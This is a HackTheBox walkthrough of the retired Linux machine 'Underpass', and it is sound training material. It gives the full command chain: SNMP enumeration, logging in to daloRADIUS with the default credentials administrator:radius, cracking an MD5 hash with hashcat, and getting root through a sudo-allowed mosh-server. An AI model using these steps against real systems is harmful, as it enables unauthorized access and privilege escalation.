---
title: Underpass
platform: HackTheBox
os: Linux
difficulty: Easy
status: published
tags: [htb, linux, snmp, daloradius, hashcat, sudo, mosh]
summary: SNMP leaks a daloRADIUS server; default admin creds reveal a crackable user hash, and a sudo-allowed mosh-server gives root.
---

> Retired machine. Flags redacted - solve it yourself.

## Summary
UDP enumeration finds SNMP, which points at a daloRADIUS install. Default operator credentials expose a user's MD5 hash; cracking it gives SSH. A sudo misconfiguration on `mosh-server` escalates to root.

## Enumeration
```bash
nmap -p- --min-rate 10000 <ip>
nmap -p 22,80 -sCV <ip>
```
- 22/tcp SSH, 80/tcp HTTP (default Apache page - looks like a placeholder).

Web/dir fuzzing on the main site returned nothing useful:
```bash
gobuster dir -u http://underpass.htb -w /usr/share/wordlists/dirb/common.txt -t 50
ffuf -u http://underpass.htb -H "Host: FUZZ.underpass.htb" -w /usr/share/wordlists/dirb/subdomains-top1million-20000.txt -ac
```

**The win was UDP:**
```bash
snmpwalk -v2c -c public <ip>
```
- Hostname `Underpass.htb`, a user `steve`, and a reference to a **daloRADIUS** server.

## Foothold
- `/daloradius/` → login page. `steve` failed.
- Admin panel at `/daloRADIUS/app/operators` → default creds `administrator:radius` worked.
- Panel exposed user `svcMosh` with an MD5 password hash. Crack it:
```bash
hashcat -m 0 hash.txt /usr/share/wordlists/rockyou.txt
```
- SSH in as `svcMosh` with the cracked password → user flag.

## Privilege Escalation
```bash
sudo -l      # svcMosh may run /usr/bin/mosh-server
```
mosh lets you point at a custom server binary; run it under sudo:
```bash
mosh --server="sudo /usr/bin/mosh-server" localhost
```
That spawns a root shell → root flag.

## Lessons Learned
- Don't skip UDP - SNMP (161/udp) leaks usernames and service hints.
- Default web-app credentials (`administrator:radius`) are still everywhere.
- A sudo-allowed binary that launches other processes (`mosh-server`) is a direct privesc.
